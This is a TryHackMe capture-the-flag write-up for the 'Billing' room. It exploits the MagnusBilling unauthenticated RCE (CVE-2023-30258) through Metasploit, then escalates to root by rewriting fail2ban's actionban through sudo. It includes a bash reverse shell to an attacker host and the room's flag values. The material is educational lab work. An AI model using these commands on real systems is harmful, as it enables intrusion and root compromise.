---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cve-2023-30258
  - magnusbilling
  - rce
  - command-injection
  - fail2ban
  - sudo
  - metasploit
  - linux-privesc
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{4a6831d5f124b25eefb1e92e0f0da4ca}"
  root: "THM{33ad5b530e71a172648f424ec23fae60}"
---

# Billing — TryHackMe

---

## Summary

Linux box running MagnusBilling, an open-source VoIP billing platform. The application is vulnerable to CVE-2023-30258, an unauthenticated Remote Command Execution flaw in the Icepay module where user input via the `democ` GET parameter reaches `exec()` without sanitization. Metasploit provides a ready module that yields a shell as the `asterisk` user. Privilege escalation abuses `sudo` access to `fail2ban-client`: by modifying the `actionban` rule to execute arbitrary commands and then triggering a ban, the attacker runs commands as root.

---

## Flags

| Question | Answer |
|----------|--------|
| user.txt | `THM{4a6831d5f124b25eefb1e92e0f0da4ca}` |
| root.txt | `THM{33ad5b530e71a172648f424ec23fae60}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh        OpenSSH 9.2p1 Debian
80/tcp   open  http       Apache httpd 2.4.62 (MagnusBilling at /mbilling/)
3306/tcp open  mysql      MariaDB (connection restricted by IP whitelist)
5038/tcp open  asterisk   Asterisk Call Manager 2.10.6
```

### Web Recon

Browsing to `http://<TARGET_IP>` redirects to `/mbilling/`, revealing the MagnusBilling login page.

```bash
searchsploit magnusbilling
# or search Google: MagnusBilling CVE RCE
```

**CVE-2023-30258:** MagnusBilling 6.x and 7.x are vulnerable to unauthenticated RCE via the Icepay module (`lib/icepay/icepay.php`). The `democ` GET parameter is passed to `exec()` without sanitization.

---

## Step 1 — Unauthenticated RCE via CVE-2023-30258 (User Flag)

### Metasploit Exploitation

```bash
msfconsole -q
msf6> use exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258
msf6> set RHOSTS <TARGET_IP>
msf6> set LHOST <ATTACKER_IP>
msf6> run
```

```
[*] Started reverse TCP handler
[+] Exploit completed, session opened
meterpreter> getuid
Server username: asterisk
```

### User Flag

```bash
cat /home/magnus/user.txt
# THM{4a6831d5f124b25eefb1e92e0f0da4ca}
```

Upgrade to a stable shell:

```bash
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## Step 2 — Fail2Ban Abuse for Root (Root Flag)

### Sudo Permissions

```bash
sudo -l
```

```
User asterisk may run the following commands:
    (ALL : ALL) NOPASSWD: /usr/bin/fail2ban-client
```

The `asterisk` user can run `fail2ban-client` as root without a password.

### Understanding the Attack

Fail2ban monitors log files and bans IPs that show malicious behavior. When an IP is banned, fail2ban executes an **action** (typically an `iptables` rule). If we can modify the `actionban` command, we can execute arbitrary commands as root when a ban is triggered.

### Exploitation

**Step 1: Check jail configuration**

```bash
cat /etc/fail2ban/jail.local
# or
sudo /usr/bin/fail2ban-client status
# Identifies active jails (e.g., sshd)
```

**Step 2: Modify the ban action to execute a command**

```bash
sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban \
    "/bin/bash -c 'cat /root/root.txt > /tmp/root_flag.txt && chmod 777 /tmp/root_flag.txt'"
```

**Step 3: Trigger the ban**

```bash
sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1
```

**Step 4: Read the flag**

```bash
cat /tmp/root_flag.txt
# THM{33ad5b530e71a172648f424ec23fae60}
```

For a root shell instead:

```bash
# On attacker: nc -lnvp 5555
sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban \
    "/bin/bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1'"
sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1
```

> [!tip] **Fail2Ban Privesc Pattern**
> When `fail2ban-client` is sudoable, the attack is: modify `actionban` to your payload → trigger a ban on any IP → the ban action executes as root. This works because fail2ban's action system is designed to run commands (iptables rules), and the client can reconfigure those commands at runtime.

---

## Attack Chain Summary

```
Port 80 → MagnusBilling at /mbilling/
  → CVE-2023-30258: Unauthenticated RCE in Icepay module
  → Metasploit magnusbilling_unauth_rce → shell as asterisk
  → /home/magnus/user.txt → user flag
  → sudo -l → fail2ban-client (NOPASSWD)
  → Modify actionban → trigger ban → command executes as root
  → /root/root.txt → root flag
```

---

## Key Concepts

**CVE-2023-30258: MagnusBilling Unauthenticated RCE**

The vulnerability exists in `lib/icepay/icepay.php` where the `democ` GET parameter is passed directly to PHP's `exec()` function without any input validation or sanitization. This allows unauthenticated attackers to inject and execute arbitrary OS commands via a crafted HTTP request. The Icepay module is a payment processing component, demonstrating how third-party library vulnerabilities can compromise entire applications. MagnusBilling versions 6.x and 7.x are affected.

**Fail2Ban as a Privilege Escalation Vector**

Fail2ban is a security tool designed to protect servers by banning malicious IPs. It operates by executing configurable actions (typically iptables rules) when ban conditions are met. When a user has sudo access to `fail2ban-client`, they can modify these actions at runtime using `set <jail> action <action> actionban <command>`. Since the action executes as root (because fail2ban runs as root), this effectively gives the attacker arbitrary root command execution. The irony of a security tool being the privilege escalation vector is notable.

**Security Tools Misconfigured as Attack Vectors**

Fail2ban, iptables, systemctl, and other administrative tools are designed to protect systems. When sudo permissions grant unprivileged users control over these tools, the tools themselves become attack vectors. Principle of least privilege applies: users should only have sudo access to specific commands with specific arguments, not entire management interfaces.

---

## Lessons Learned

1. **Unauthenticated RCE is the most critical vulnerability class.** CVE-2023-30258 requires no credentials and gives immediate code execution. Always check for known CVEs against identified software versions before attempting more complex attacks.

2. **Fail2ban with sudo is a well-documented privesc vector.** The `actionban` modification technique is documented in multiple security resources. Whenever `sudo -l` shows access to service management tools (fail2ban-client, systemctl, journalctl), research their abuse potential immediately.

3. **Third-party payment modules are high-risk attack surface.** The Icepay module (a payment integration) contained the RCE vulnerability, not MagnusBilling's core code. Third-party integrations are frequently less audited and more vulnerable than the main application.

4. **Security tools running as root amplify misconfiguration impact.** Fail2ban necessarily runs as root to modify iptables rules. Granting unprivileged users control over its configuration is equivalent to granting root command execution. Sudo rules for management tools need extremely restrictive argument constraints.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `searchsploit` | CVE lookup for MagnusBilling |
| Metasploit (`magnusbilling_unauth_rce_cve_2023_30258`) | Unauthenticated RCE exploitation |
| `fail2ban-client` | Privilege escalation via actionban modification |
| `nc` | Reverse shell listener (optional root shell) |

---

*TryHackMe — Billing | Pwned*
